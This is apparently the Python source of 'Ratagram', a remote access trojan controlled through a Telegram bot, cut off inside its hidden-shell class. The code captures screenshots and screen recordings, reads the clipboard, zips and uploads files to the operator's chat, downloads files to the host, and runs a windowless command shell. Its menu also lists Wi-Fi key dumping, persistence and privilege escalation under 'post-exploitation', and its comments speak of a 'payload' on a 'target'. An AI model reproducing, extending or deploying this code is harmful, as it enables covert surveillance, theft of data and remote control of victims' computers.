"""Ratagram Telegram control channel.

Configuration comes from the environment. The token is never written into the
source file, because that guarantees it ends up in a git history:

    RATAGRAM_TG_TOKEN   bot API token from @BotFather   (required)
    RATAGRAM_TG_CHAT    the only chat id allowed to control this host (required)
"""

import csv
import fnmatch
import getpass
import io
import os
import platform
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import zipfile

import requests

import ratagram_mp4
from ratagram_common import run_command, safe_name

CONFIG_NAME = "ratagram.env"
# A template shipped in a build must never be used as a live setting: polling
# the API with "PASTE_BOT_TOKEN_HERE" returns 401 forever, with nothing visible
# to explain it - especially in a windowless build.
CONFIG_PLACEHOLDER_MARKERS = (
    "PASTE",
    "CHANGEME",
    "CHANGE_ME",
    "YOUR_TOKEN",
    "YOUR_CHAT",
    "XXXX",
    "TODO",
    "<",
    ">",
)
_CONFIG_PATH = None
_CONFIG_PLACEHOLDERS = []
_LOG_HANDLE = None


def _config_default_path():
    base = os.path.dirname(
        os.path.abspath(sys.executable if getattr(sys, "frozen", False) else __file__)
    )
    return os.path.join(base, CONFIG_NAME)


def _config_candidates():
    explicit = os.environ.get("RATAGRAM_CONFIG", "").strip()
    if explicit:
        return [explicit]
    return [_config_default_path(), os.path.join(os.getcwd(), CONFIG_NAME)]


def _is_placeholder(value):
    """True for a template value that was never edited."""
    if not value:
        return False
    upper = value.upper()
    return any(marker.upper() in upper for marker in CONFIG_PLACEHOLDER_MARKERS)


def _read_env_file(path):
    """Parse KEY=VALUE lines, ignoring comments, blanks and junk."""
    pairs = []
    try:
        with open(path, "r", encoding="utf-8-sig", errors="replace") as handle:
            for raw in handle:
                line = raw.strip()
                if not line or line[0] in "#;" or "=" not in line:
                    continue
                key, _, value = line.partition("=")
                key = key.strip()
                value = value.strip()
                if not key:
                    continue
                if len(value) >= 2 and value[0] == value[-1] and value[0] in "\"'":
                    value = value[1:-1]
                pairs.append((key, value))
    except OSError:
        return None
    return pairs


def _load_config():
    """Apply the config file without overriding the environment.

    The environment wins so `set RATAGRAM_TG_TOKEN=...` for one test run is never
    silently ignored, and so a stale file cannot override a deliberate setting.
    Placeholders are recorded and skipped, never applied.
    """
    global _CONFIG_PATH
    for candidate in _config_candidates():
        if not os.path.isfile(candidate):
            continue
        pairs = _read_env_file(candidate)
        if not pairs:
            continue
        _CONFIG_PATH = candidate
        for key, value in pairs:
            if not key.upper().startswith("RATAGRAM_") or not value:
                continue
            if _is_placeholder(value):
                _CONFIG_PLACEHOLDERS.append(key)
                continue
            if not os.environ.get(key, "").strip():
                os.environ[key] = value
        return candidate
    return None


def _log_path():
    explicit = os.environ.get("RATAGRAM_TG_LOG", "").strip()
    if explicit:
        return explicit
    return os.path.join(
        os.path.dirname(
            os.path.abspath(sys.executable if getattr(sys, "frozen", False) else __file__)
        ),
        "ratagram-tg.log",
    )


def _setup_logging():
    """Give a windowless build somewhere to print.

    A --noconsole build has sys.stdout set to None, so every print() in this
    file would raise AttributeError and the channel would die without a trace.
    Rebinding to a file keeps all of them working and makes a silent failure
    diagnosable from the log beside the executable.
    """
    global _LOG_HANDLE
    if _LOG_HANDLE is not None:
        return _LOG_HANDLE
    if sys.stdout is not None and not os.environ.get("RATAGRAM_TG_LOG"):
        return None
    try:
        _LOG_HANDLE = open(_log_path(), "a", encoding="utf-8", buffering=1)
    except OSError:
        return None
    sys.stdout = _LOG_HANDLE
    sys.stderr = _LOG_HANDLE
    return _LOG_HANDLE


_config_file = _load_config()

TOKEN = os.environ.get("RATAGRAM_TG_TOKEN", "").strip()
CHAT_ID = os.environ.get("RATAGRAM_TG_CHAT", "").strip()

API = "https://api.telegram.org/bot%s" % TOKEN
HTTP_TIMEOUT = 30
POLL_TIMEOUT = 60
MAX_MESSAGE = 4000  # Telegram's hard limit is 4096; leave room for a suffix
MAX_UPLOAD = 50 * 1024 * 1024  # bot sendDocument cap
MAX_DOWNLOAD = 100 * 1024 * 1024
COMMAND_TIMEOUT = float(os.environ.get("RATAGRAM_CMD_TIMEOUT", "300"))
ERROR_BACKOFF = 5.0
# A command that runs longer than this gets an acknowledgement first. Without
# it a slow command looks identical to a dead bot, because the poller is inside
# handle_updates and cannot answer anything until the command returns.
SLOW_COMMAND_AFTER = 5.0
MAX_OUTPUT = 6000  # characters returned per command; Telegram caps at 4096/msg
MAX_ENTRIES = 60   # rows in a listing before it is cut

# Any console child inherits the agent's console unless this flag says
# otherwise. When it did, closing that window - or typing `exit` in it -
# delivered CTRL_CLOSE to the whole console group and terminated the agent with
# STATUS_CONTROL_C_EXIT (0xC000013A). Nothing the agent starts may share its
# console, and `open cmd` no longer creates a window at all.
CREATE_NO_WINDOW = 0x08000000

# How long one command may run inside the hidden shell before it is treated as
# wedged. The shell has to be restarted at that point: its sentinel may still
# arrive later and would be misread as the answer to the next command.
SHELL_TIMEOUT = float(os.environ.get("RATAGRAM_SHELL_TIMEOUT", "120"))
_SHELL = None  # the live ShellSession, or None

HELP_TEXT = """
HELP MENU

SYSTEM
info                     | System information
ps                       | Processes, largest memory first
kill <pid>               | Terminate a process
net                      | Active connections and listeners
users                    | Logged-on sessions
drives                   | Volumes and free space
services [filter]        | Running services
tasks                    | Non-Microsoft scheduled tasks
env                      | Environment variables

FILES
ls [path]                | List a directory
find <pattern> [path]    | Find files by name
zip <path>               | Zip a file or folder and send it
download <file>          | Send a file to this chat
send a document here     | Save it to the current directory
cd <dir> / cd ..         | Change the working directory

SCREEN AND MEDIA
screenshot               | Capture the screen
record [secs] [fps]      | Record the screen to mp4 (sharp, seekable)
clip                     | Read the clipboard
msg <text>               | Show a message box on the desktop

CONTROL
run <command>            | Run one command, one-off
open cmd                 | Start a hidden shell; later messages run inside it
close cmd / exit         | End the hidden shell
open <path|url>          | Launch a file, folder or URL on the desktop
lock                     | Lock the workstation

POST-EXPLOITATION
wifi                     | Saved Wi-Fi profiles and keys (keys need admin)
persist [install|status|uninstall] [method] [name]
privesc                  | Integrity, privileges, escalation paths

OTHER
get <url>                | Download a URL to this host
location                 | IP-based geolocation
help                     | This menu
"""


# --------------------------------------------------------------------------- #
# Telegram API
# --------------------------------------------------------------------------- #
def api(method, **kwargs):
    kwargs.setdefault("timeout", HTTP_TIMEOUT)
    return requests.post("%s/%s" % (API, method), **kwargs)


def get_updates(offset):
    try:
        response = api(
            "getUpdates",
            json={"offset": offset, "timeout": POLL_TIMEOUT},
            timeout=POLL_TIMEOUT + 15,
        )
    except requests.RequestException:
        return []
    if response.status_code != 200:
        return []
    try:
        return response.json().get("result", []) or []
    except ValueError:
        return []


def retry_after(response, default=2.0):
    """Read the delay the API asks for, bounded so a hostile value can't stall us."""
    try:
        payload = response.json() or {}
    except (ValueError, AttributeError):
        return default
    value = (payload.get("parameters") or {}).get("retry_after")
    try:
        return max(1.0, min(float(value), 60.0))
    except (TypeError, ValueError):
        return default


def send_message(text):
    """Send text, splitting anything over the API limit instead of dropping it.

    Every chunk is checked. The original code ignored the response object
    entirely, so once a long reply tripped the per-chat rate limit the rejected
    chunks disappeared and the operator saw a truncated result with no sign
    that anything was missing. A 429 is now retried after the advertised delay;
    any other rejection is reported instead of being swallowed.
    """
    if not text:
        return
    chunks = []
    while text:
        if len(text) <= MAX_MESSAGE:
            chunks.append(text)
            break
        cut = text.rfind("\n", 0, MAX_MESSAGE)
        if cut <= 0:
            cut = MAX_MESSAGE
        chunks.append(text[:cut])
        text = text[cut:].lstrip("\n")
    for chunk in chunks:
        for attempt in range(3):
            try:
                response = api("sendMessage", json={"chat_id": CHAT_ID, "text": chunk})
            except requests.RequestException as exc:
                # Transport failure: drop the chunk but never kill the channel.
                print("could not send message: %s" % exc)
                break
            if response.status_code == 200:
                break
            if response.status_code == 429 and attempt < 2:
                time.sleep(retry_after(response))
                continue
            print("could not send message: HTTP %s" % response.status_code)
            break


def delete_message(message_id):
    """Best-effort tidy-up of the command message.

    "message to delete not found" is normal: the operator may already have
    removed it, or a retried update refers to a message that is gone. Reporting
    that as a failure made a harmless race look like a broken channel.
    """
    try:
        response = api("deleteMessage", json={"chat_id": CHAT_ID, "message_id": message_id})
        if response.status_code == 200:
            return
        description = ""
        try:
            description = str((response.json() or {}).get("description", ""))
        except ValueError:
            description = ""
        if "not found" in description.lower():
            return
        print("could not delete message %s: HTTP %s %s"
              % (message_id, response.status_code, description))
    except requests.RequestException as exc:
        print("could not delete message %s: %s" % (message_id, exc))


def send_document(path, caption=None):
    try:
        size = os.path.getsize(path)
    except OSError as exc:
        return "cannot read %s: %s" % (path, exc)
    if size > MAX_UPLOAD:
        return "%s is %d bytes; the bot API limit is %d" % (path, size, MAX_UPLOAD)
    try:
        with open(path, "rb") as handle:
            fields = {"chat_id": CHAT_ID}
            if caption:
                fields["caption"] = caption[:1024]
            response = api(
                "sendDocument",
                data=fields,
                files={"document": (os.path.basename(path), handle)},
                timeout=300,
            )
    except OSError as exc:
        return "cannot read %s: %s" % (path, exc)
    except requests.RequestException as exc:
        return "upload failed: %s" % exc
    if response.status_code != 200:
        return "upload failed: HTTP %s" % response.status_code
    return None


def send_video(path, caption=None):
    """Send an MP4 as a video, so Telegram gives it a player and a timeline.

    sendDocument delivers the same bytes but the operator has to download them
    to watch, so video is tried first and the caller falls back to a document.
    """
    try:
        size = os.path.getsize(path)
    except OSError as exc:
        return "cannot read %s: %s" % (path, exc)
    if size > MAX_UPLOAD:
        return "%s is %d bytes; the bot API limit is %d" % (path, size, MAX_UPLOAD)
    try:
        with open(path, "rb") as handle:
            fields = {"chat_id": CHAT_ID, "supports_streaming": "true"}
            if caption:
                fields["caption"] = caption[:1024]
            response = api(
                "sendVideo",
                data=fields,
                files={"video": (os.path.basename(path), handle)},
                timeout=300,
            )
    except OSError as exc:
        return "cannot read %s: %s" % (path, exc)
    except requests.RequestException as exc:
        return "upload failed: %s" % exc
    if response.status_code != 200:
        detail = ""
        try:
            detail = (response.json().get("description") or "")[:200]
        except ValueError:
            pass
        return ("upload failed: HTTP %s %s" % (response.status_code, detail)).strip()
    return None


# --------------------------------------------------------------------------- #
# Commands
# --------------------------------------------------------------------------- #
def cmd_screenshot():
    try:
        from PIL import ImageGrab
    except ImportError:
        return "pillow is not installed (pip install pillow)"
    handle, path = tempfile.mkstemp(prefix="ratagram-shot-", suffix=".png")
    os.close(handle)
    try:
        ImageGrab.grab().save(path)
        error = send_document(path)
        return error or "Screenshot sent."
    except Exception as exc:
        return "screenshot failed: %s" % exc
    finally:
        try:
            os.unlink(path)
        except OSError:
            pass


def cmd_info():
    fields = [
        ("Platform", platform.platform()),
        ("System", platform.system()),
        ("Hostname", platform.node()),
        ("Release", platform.release()),
        ("Version", platform.version()),
        ("Machine", platform.machine()),
        ("Processor", platform.processor()),
        ("CPU cores", os.cpu_count()),
        # os.getlogin() raises OSError when there is no controlling terminal,
        # which is exactly the case under a service or scheduled task.
        ("User", getpass.getuser()),
        ("CWD", os.getcwd()),
    ]
    return "\n".join("%s: %s" % (key, value) for key, value in fields)


def cmd_location():
    try:
        who = requests.get("https://ifconfig.me/ip", timeout=HTTP_TIMEOUT)
        public_ip = who.text.strip()
    except requests.RequestException as exc:
        return "could not determine public IP: %s" % exc
    if not public_ip:
        return "could not determine public IP"
    try:
        response = requests.get(
            "http://ip-api.com/json/%s" % public_ip, timeout=HTTP_TIMEOUT
        )
        data = response.json()
    except (requests.RequestException, ValueError) as exc:
        return "geolocation lookup failed: %s" % exc
    if data.get("status") == "fail":
        return "geolocation lookup failed: %s" % data.get("message", "unknown error")
    return "\n".join(
        [
            "IP: %s" % public_ip,
            "Country: %s" % data.get("country"),
            "Region: %s" % data.get("region"),
            "City: %s" % data.get("city"),
            "Latitude: %s" % data.get("lat"),
            "Longitude: %s" % data.get("lon"),
            "Timezone: %s" % data.get("timezone"),
            "ISP: %s" % data.get("isp"),
        ]
    )


def cmd_download(name):
    path = os.path.expanduser(name.strip().strip('"').strip("'"))
    if not os.path.isfile(path):
        return "not a file: %s" % path
    return send_document(path, caption=os.path.basename(path)) or "File sent."


def cmd_get(url):
    url = url.strip()
    if not url.lower().startswith(("http://", "https://")):
        return "only http(s) URLs are supported"
    try:
        with requests.get(url, timeout=HTTP_TIMEOUT, stream=True) as response:
            if response.status_code != 200:
                return "HTTP %s for %s" % (response.status_code, url)
            # Derive a safe local name: query strings and trailing slashes used
            # to produce invalid or empty filenames.
            guess = response.url.split("/")[-1].split("?")[0]
            name = safe_name(guess, "download.bin")
            target = os.path.join(os.getcwd(), name)
            written = 0
            with open(target, "wb") as handle:
                for block in response.iter_content(64 * 1024):
                    if not block:
                        continue
                    written += len(block)
                    if written > MAX_DOWNLOAD:
                        handle.close()
                        os.unlink(target)
                        return "refusing: file exceeds %d bytes" % MAX_DOWNLOAD
                    handle.write(block)
    except requests.RequestException as exc:
        return "download failed: %s" % exc
    except OSError as exc:
        return "cannot write %s: %s" % (name, exc)
    return "Saved %s (%d bytes)" % (target, written)


def cmd_cd(target):
    target = target.strip().strip('"').strip("'")
    if not target:
        return "cwd: %s" % os.getcwd()
    if target == "..":
        target = os.path.dirname(os.getcwd())
    else:
        target = os.path.expanduser(target)
    try:
        os.chdir(target)
    except OSError as exc:
        return "cd: %s" % exc
    if _shell_open():
        # Keep the hidden shell and the agent in step, or `ls` and `record`
        # would work in one directory while the shell writes to another.
        _SHELL.run('cd /d "%s"' % os.getcwd(), timeout=15)
    return "cwd: %s" % os.getcwd()


def _clip(text, limit=MAX_OUTPUT):
    """Bound one reply. send_message splits at 4000, so anything longer turns a
    single command into a burst of messages and can trip the per-chat limit."""
    text = (text or "").rstrip()
    if len(text) <= limit:
        return text or "(no output)"
    return text[:limit] + "\n[cut at %d characters]" % limit


def _expand(path):
    path = (path or "").strip().strip('"').strip("'")
    if not path:
        return os.getcwd()
    return os.path.expanduser(os.path.expandvars(path))


def _human(size):
    value = float(size)
    for unit in ("B", "KB", "MB", "GB"):
        if value < 1024 or unit == "GB":
            return ("%d B" % value) if unit == "B" else ("%.1f %s" % (value, unit))
        value /= 1024.0
    return "%.1f GB" % value


def cmd_ps():
    if os.name == "nt":
        text, _code, _cut = run_command("tasklist /FO CSV /NH", timeout=60)
        rows = []
        for row in csv.reader(io.StringIO(text)):
            if len(row) < 5:
                continue
            image, pid, session, _number, memory = row[:5]
            digits = re.sub(r"[^0-9]", "", memory)
            rows.append((int(digits or 0), image, pid, session))
        rows.sort(reverse=True)
        lines = ["%9s  %-28s %-7s %s" % ("MEM KB", "IMAGE", "PID", "SESSION")]
        for memory, image, pid, session in rows[:MAX_ENTRIES]:
            lines.append("%9d  %-28s %-7s %s" % (memory, image[:28], pid, session))
        lines.append("(%d processes)" % len(rows))
        return "\n".join(lines)
    text, _code, _cut = run_command("ps -eo rss,pid,comm --sort=-rss", timeout=60)
    return _clip(text)


def cmd_kill(rest):
    target = rest.strip()
    if not target:
        return "usage: kill <pid>   (pids come from ps)"
    if not target.isdigit():
        return "kill needs a numeric pid, not %r" % target
    pid = int(target)
    # Killing the agent itself ends the channel with no way back except a
    # reboot or another shell, and the onefile build has a parent process too.
    ours = {os.getpid()}
    try:
        ours.add(os.getppid())
    except OSError:
        pass
    if pid in ours:
        return "refusing to kill the agent's own process (%d)" % pid
    if os.name == "nt":
        text, code, _cut = run_command("taskkill /F /PID %d" % pid, timeout=30)
    else:
        text, code, _cut = run_command("kill -9 %d" % pid, timeout=30)
    return _clip("exit %s\n%s" % (code, text))


def cmd_net():
    if os.name == "nt":
        text, _code, _cut = run_command("netstat -ano", timeout=60)
    else:
        text, _code, _cut = run_command("ss -tunap 2>/dev/null || netstat -tunap", timeout=60)
    lines = [line for line in text.splitlines() if line.strip()]
    if not lines:
        return "no connection table available"
    body = "\n".join(lines[:220])
    return _clip("(%d rows)\n%s" % (len(lines), body))


def cmd_users():
    if os.name == "nt":
        text, _code, _cut = run_command("query user", timeout=30)
    else:
        text, _code, _cut = run_command("who", timeout=30)
    if not text.strip():
        return "no interactive sessions"
    return _clip(text)


def cmd_drives():
    lines = []
    if os.name == "nt":
        import ctypes

        mask = ctypes.windll.kernel32.GetLogicalDrives()
        for index in range(26):
            if not mask & (1 << index):
                continue
            root = "%s:\\" % chr(65 + index)
            try:
                usage = shutil.disk_usage(root)
            except OSError as exc:
                lines.append("%s unavailable (%s)" % (root, exc))
                continue
            percent = 100.0 * usage.free / usage.total if usage.total else 0.0
            lines.append(
                "%s %8s free of %8s (%2.0f%% free)"
                % (root, _human(usage.free), _human(usage.total), percent)
            )
        return "\n".join(lines) or "no drives reported"
    try:
        usage = shutil.disk_usage("/")
    except OSError as exc:
        return "disk usage unavailable: %s" % exc
    return "/ %s free of %s" % (_human(usage.free), _human(usage.total))


def cmd_services(flt):
    flt = flt.strip().lower()
    if os.name != "nt":
        text, _code, _cut = run_command(
            "systemctl list-units --type=service --state=running --no-pager "
            "2>/dev/null || service --status-all 2>&1",
            timeout=60,
        )
        return _clip(text)
    # sc is used instead of Get-Service: it is a native binary, so there is no
    # PowerShell start-up cost and no quoting through cmd.
    text, _code, _cut = run_command("sc query type= service state= all", timeout=60)
    items = []
    current = {}
    for raw in text.splitlines():
        line = raw.strip()
        if line.startswith("SERVICE_NAME:"):
            current = {"name": line.split(":", 1)[1].strip()}
        elif line.startswith("DISPLAY_NAME:"):
            current["display"] = line.split(":", 1)[1].strip()
        elif line.startswith("STATE") and ":" in line:
            parts = line.split(":", 1)[1].split()
            current["state"] = parts[-1] if parts else ""
            if current.get("name"):
                items.append(current)
            current = {}
    running = [item for item in items if item.get("state") == "RUNNING"]
    shown = [
        item
        for item in running
        if not flt
        or flt in item["name"].lower()
        or flt in (item.get("display") or "").lower()
    ]
    lines = [
        "%d running of %d services%s"
        % (len(running), len(items), (" matching %r" % flt) if flt else "")
    ]
    for item in shown[:MAX_ENTRIES]:
        lines.append("%-30s %s" % (item["name"][:30], (item.get("display") or "")[:60]))
    if len(shown) > MAX_ENTRIES:
        lines.append("... %d more" % (len(shown) - MAX_ENTRIES))
    return "\n".join(lines)


def cmd_tasks():
    if os.name != "nt":
        text, _code, _cut = run_command("crontab -l 2>&1", timeout=30)
        return _clip(text)
    text, _code, _cut = run_command("schtasks /query /fo csv /nh", timeout=60)
    rows = []
    for row in csv.reader(io.StringIO(text)):
        if len(row) < 3:
            continue
        name = row[0]
        # Everything under \Microsoft\ ships with Windows; the interesting
        # entries are the ones somebody added.
        if name.startswith("\\Microsoft\\") or name.upper() == "TASKSCHEDULER":
            continue
        rows.append((name, row[1], row[2]))
    lines = ["%d non-Microsoft tasks" % len(rows)]
    for name, next_run, status in rows[:MAX_ENTRIES]:
        lines.append("%-44s %-20s %s" % (name[:44], next_run[:20], status))
    if len(rows) > MAX_ENTRIES:
        lines.append("... %d more" % (len(rows) - MAX_ENTRIES))
    return "\n".join(lines)


_ENV_SECRETS = ("TOKEN", "SECRET", "PASSWORD", "PASSWD", "APIKEY", "API_KEY",
                "PRIVATE", "CREDENTIAL")


def cmd_env():
    lines = []
    for key in sorted(os.environ, key=str.upper):
        value = os.environ[key]
        upper = key.upper()
        # The channel's own bot token lives in this environment; echoing it
        # would copy the credential into the chat history for no benefit.
        if any(word in upper for word in _ENV_SECRETS):
            value = "<redacted>"
        elif len(value) > 160:
            value = value[:160] + "..."
        lines.append("%s=%s" % (key, value))
    return _clip("\n".join(lines))


def cmd_ls(path):
    target = _expand(path)
    if os.path.isfile(target):
        try:
            stat = os.stat(target)
        except OSError as exc:
            return "cannot stat %s: %s" % (target, exc)
        return "%s  %s  %s" % (
            _human(stat.st_size),
            time.strftime("%Y-%m-%d %H:%M", time.localtime(stat.st_mtime)),
            target,
        )
    try:
        entries = list(os.scandir(target))
    except OSError as exc:
        return "cannot list %s: %s" % (target, exc)

    def key(entry):
        return entry.name.lower()

    dirs, files = [], []
    for entry in entries:
        try:
            (dirs if entry.is_dir() else files).append(entry)
        except OSError:
            files.append(entry)
    dirs.sort(key=key)
    files.sort(key=key)
    lines = ["%s  (%d entries)" % (target, len(entries))]
    for entry in (dirs + files)[:MAX_ENTRIES]:
        try:
            stat = entry.stat()
            size = "<DIR>" if entry.is_dir() else _human(stat.st_size)
            stamp = time.strftime("%Y-%m-%d %H:%M", time.localtime(stat.st_mtime))
        except OSError:
            size, stamp = "?", "?"
        lines.append("%9s  %s  %s" % (size, stamp, entry.name))
    if len(entries) > MAX_ENTRIES:
        lines.append("... %d more" % (len(entries) - MAX_ENTRIES))
    return "\n".join(lines)


def cmd_find(rest):
    parts = rest.split(None, 1)
    if not parts:
        return "usage: find <pattern> [path]"
    pattern = parts[0].lower()
    root = _expand(parts[1] if len(parts) > 1 else "")
    matches = []
    stopped = False
    deadline = time.time() + 25.0
    for dirpath, dirnames, filenames in os.walk(root, onerror=lambda _exc: None):
        if time.time() > deadline:
            stopped = True
            break
        dirnames[:] = dirnames[:200]
        for name in dirnames + filenames:
            lowered = name.lower()
            if pattern in lowered or fnmatch.fnmatch(lowered, pattern):
                matches.append(os.path.join(dirpath, name))
                if len(matches) >= 200:
                    stopped = True
                    break
        if len(matches) >= 200:
            break
    if not matches:
        return "no match for %r under %s" % (pattern, root)
    lines = ["%d match(es) under %s%s" % (len(matches), root, " (stopped)" if stopped else "")]
    lines.extend(matches[:MAX_ENTRIES])
    return _clip("\n".join(lines))


def cmd_zip(rest):
    if not rest.strip():
        return "usage: zip <file or folder>"
    target = _expand(rest)
    if not os.path.exists(target):
        return "not found: %s" % target
    workdir = tempfile.mkdtemp(prefix="ratagram-zip-")
    try:
        base = safe_name(os.path.basename(target.rstrip("\\/")) or "archive", "archive")
        archive = os.path.join(workdir, base + ".zip")
        if os.path.isdir(target):
            shutil.make_archive(os.path.join(workdir, base), "zip", root_dir=target)
        else:
            with zipfile.ZipFile(archive, "w", zipfile.ZIP_DEFLATED) as bundle:
                bundle.write(target, arcname=os.path.basename(target))
        if not os.path.exists(archive):
            return "could not create the archive for %s" % target
        size = os.path.getsize(archive)
        if size > MAX_UPLOAD:
            return "archive is %d bytes; the bot API limit is %d" % (size, MAX_UPLOAD)
        error = send_document(archive, caption="%s (%s)" % (base, _human(size)))
        return error or "Sent %s.zip (%s)." % (base, _human(size))
    except (OSError, zipfile.BadZipFile) as exc:
        return "zip failed: %s" % exc
    finally:
        shutil.rmtree(workdir, ignore_errors=True)


def _find_ffmpeg():
    """ffmpeg if this host has one. A drop-in beside the payload beats PATH,
    because a target with no ffmpeg installed can still be given one file."""
    explicit = os.environ.get("RATAGRAM_FFMPEG", "").strip()
    if explicit:
        return explicit if os.path.isfile(explicit) else None
    base = os.path.dirname(
        os.path.abspath(sys.executable if getattr(sys, "frozen", False) else __file__)
    )
    # A onefile build also looks inside its unpacked bundle, so ffmpeg can be
    # embedded with --add-binary instead of living beside the exe.
    roots = [base, getattr(sys, "_MEIPASS", "")]
    for root in roots:
        if not root:
            continue
        for name in ("ffmpeg.exe", "ffmpeg"):
            candidate = os.path.join(root, name)
            if os.path.isfile(candidate):
                return candidate
    return shutil.which("ffmpeg")


def _capture_frames(seconds, fps, width_limit=1280, quality=70):
    """Grab the screen as JPEG frames, keeping the real capture timestamps.

    Timestamps, not `1/fps`: a VM takes 80-150 ms per grab, so a nominal 10 fps
    is a fiction and spacing frames evenly would make the clip play too fast.
    """
    from PIL import ImageGrab

    frames = []
    deadline = time.time() + seconds
    interval = 1.0 / fps
    while time.time() < deadline:
        grabbed = time.time()
        try:
            shot = ImageGrab.grab()
        except OSError:
            break
        if shot.mode != "RGB":
            shot = shot.convert("RGB")
        if shot.width > width_limit:
            height = max(2, int(shot.height * width_limit / float(shot.width)))
            shot = shot.resize((width_limit, height))
        buffer = io.BytesIO()
        shot.save(buffer, format="JPEG", quality=quality)
        frames.append((buffer.getvalue(), time.time(), shot.size))
        time.sleep(max(0.0, interval - (time.time() - grabbed)))
    return frames


def _as_samples(frames):
    """Turn captures into (jpeg, duration) samples for the MP4 writer."""
    samples = []
    for index, (jpeg, stamp, _size) in enumerate(frames):
        if index + 1 < len(frames):
            delta = int(round((frames[index + 1][1] - stamp) * ratagram_mp4.TIMESCALE))
        else:
            # The last frame has no successor, so reuse the previous gap; a zero
            # duration is read as a dropped frame by some demuxers.
            delta = samples[-1][1] if samples else ratagram_mp4.TIMESCALE // 10
        samples.append((jpeg, max(1, delta)))
    return samples


def cmd_record(rest):
    parts = rest.split()
    try:
        seconds = int(parts[0]) if parts else 8
        fps = int(parts[1]) if len(parts) > 1 else 10
    except ValueError:
        return "usage: record [seconds] [fps]"
    seconds = max(1, min(seconds, 60))
    fps = max(1, min(fps, 30))

    # RATAGRAM_RECORD_DIR keeps the file instead of deleting it, which is how a
    # recording can be pulled off a host and inspected when a player misbehaves.
    keep = os.environ.get("RATAGRAM_RECORD_DIR", "").strip()
    workdir = keep or tempfile.mkdtemp(prefix="ratagram-rec-")
    try:
        os.makedirs(workdir, exist_ok=True)
    except OSError as exc:
        return "cannot use %s: %s" % (workdir, exc)
    target = os.path.join(workdir, "recording.mp4")
    try:
        ffmpeg = _find_ffmpeg()
        if ffmpeg:
            # baseline + CAVLC and a one-second keyframe interval: baseline is
            # what old Android and iOS decode without a hardware fallback, and
            # frequent keyframes are what make the timeline scrubbable. The
            # previous mjpeg-in-mp4 output was rejected as black video by phone
            # galleries, which is a codec-support problem, not a muxing one.
            #
            # No explicit -level. A level label has to fit the frame, and 3.1
            # allows 3600 macroblocks: a 2560x1600 desktop is 16000, so pinning
            # 3.1 produced a mislabelled stream that ffmpeg and Telegram played
            # while a conformant hardware decoder would reject it. Left to
            # x264, the level is derived from the frame it actually encodes.
            line = (
                '"%s" -y -loglevel error -f gdigrab -framerate %d -t %d -i desktop '
                "-c:v libx264 -preset veryfast -crf 22 -profile:v baseline "
                "-pix_fmt yuv420p -g %d "
                '-vf "scale=trunc(iw/2)*2:trunc(ih/2)*2" -movflags +faststart "%s"'
                % (ffmpeg, fps, seconds, fps, target)
            )
            text, code, _cut = run_command(line, timeout=seconds + 120)
            if code != 0 or not os.path.exists(target):
                return "ffmpeg failed (exit %s): %s" % (code, _clip(text, 600))
            engine = "h264"
            advisory = ""
        else:
            frames = _capture_frames(seconds, fps)
            if not frames:
                return (
                    "could not capture the screen; the desktop has to be "
                    "unlocked and visible to this session"
                )
            width, height = frames[0][2]
            ratagram_mp4.write_mjpeg_mp4(target, _as_samples(frames), width, height)
            engine = "mjpeg"
            # Do not pretend this is a normal video: a phone gallery decodes
            # mjpeg-in-mp4 to black, and the operator would have no idea why.
            advisory = (
                "\nNo ffmpeg on this host, so this is mjpeg-in-mp4: Telegram and "
                "VLC play it, but phone galleries show it black. Put ffmpeg.exe "
                "beside the payload (or set RATAGRAM_FFMPEG) for portable h264."
            )

        size = os.path.getsize(target)
        if size > MAX_UPLOAD:
            return (
                "recording is %d bytes; the bot API limit is %d - ask for fewer "
                "seconds or a lower fps" % (size, MAX_UPLOAD)
            )
        caption = "%ds at %dfps, %s (%s)" % (seconds, fps, engine, _human(size))
        error = send_video(target, caption=caption)
        if error is None:
            return "Recording sent: %s.%s" % (caption, advisory)
        # Video upload can be refused on codec grounds; the bytes are still good.
        fallback = send_document(target, caption=caption)
        if fallback is None:
            return "Recording sent as a file: %s (video upload said: %s)%s" % (
                caption,
                error,
                advisory,
            )
        return fallback + advisory
    except OSError as exc:
        return "recording failed: %s" % exc
    finally:
        if not keep:
            shutil.rmtree(workdir, ignore_errors=True)


def cmd_clip():
    if os.name != "nt":
        text, _code, _cut = run_command(
            "xclip -selection clipboard -o 2>/dev/null || xsel -b 2>/dev/null || pbpaste",
            timeout=15,
        )
        return _clip(text)
    import ctypes
    from ctypes import wintypes

    user32 = ctypes.windll.user32
    kernel32 = ctypes.windll.kernel32
    # Without explicit prototypes a 64-bit clipboard handle is truncated to
    # 32 bits and wstring_at() reads a wild pointer.
    user32.GetClipboardData.restype = wintypes.HANDLE
    kernel32.GlobalLock.restype = ctypes.c_void_p
    kernel32.GlobalLock.argtypes = [wintypes.HANDLE]
    kernel32.GlobalUnlock.argtypes = [wintypes.HANDLE]
    cf_unicode = 13
    if not user32.OpenClipboard(None):
        return "clipboard is held by another process; try again"
    try:
        handle = user32.GetClipboardData(cf_unicode)
        if not handle:
            return "(clipboard holds no text)"
        pointer = kernel32.GlobalLock(handle)
        if not pointer:
            return "(could not lock the clipboard data)"
        try:
            text = ctypes.wstring_at(pointer)
        finally:
            kernel32.GlobalUnlock(handle)
    finally:
        user32.CloseClipboard()
    return _clip(text.strip() or "(clipboard is empty)")


def _show_message_box(text):
    import ctypes

    mb_ok = 0x0
    mb_iconinformation = 0x40
    mb_setforeground = 0x10000
    mb_topmost = 0x40000
    ctypes.windll.user32.MessageBoxW(
        None,
        text[:1000],
        "Message",
        mb_ok | mb_iconinformation | mb_setforeground | mb_topmost,
    )


def cmd_msg(rest):
    text = rest.strip()
    if not text:
        return "usage: msg <text>"
    if os.name != "nt":
        quoted = text.replace("'", "'\\''")
        _out, code, _cut = run_command("notify-send 'Message' '%s'" % quoted, timeout=15)
        return "message shown" if code == 0 else "could not show a message"
    # MessageBoxW blocks until somebody clicks OK, so it runs on its own thread:
    # otherwise a popup nobody sees would freeze the channel.
    threading.Thread(target=_show_message_box, args=(text,), daemon=True).start()
    return "message box shown on the desktop"


class ShellSession:
    """A persistent cmd.exe with no window, driven from the chat.

    `open cmd` used to launch a real console window on the target's desktop.
    That was wrong twice: the operator cannot see or type into that window from
    the chat, and closing it killed the agent, because the child shared the
    agent's console and CTRL_CLOSE went to the whole console group.

    Pipes plus CREATE_NO_WINDOW remove both problems. Nothing appears on the
    desktop, so nothing can be closed behind the agent's back, and state (the
    working directory, `set` variables, programs started with `start`) survives
    between messages.

    Completion is detected with an echoed sentinel instead of an idle timeout:
    the shell prints the token on its own line once the command returns, which
    is what says the output is complete.
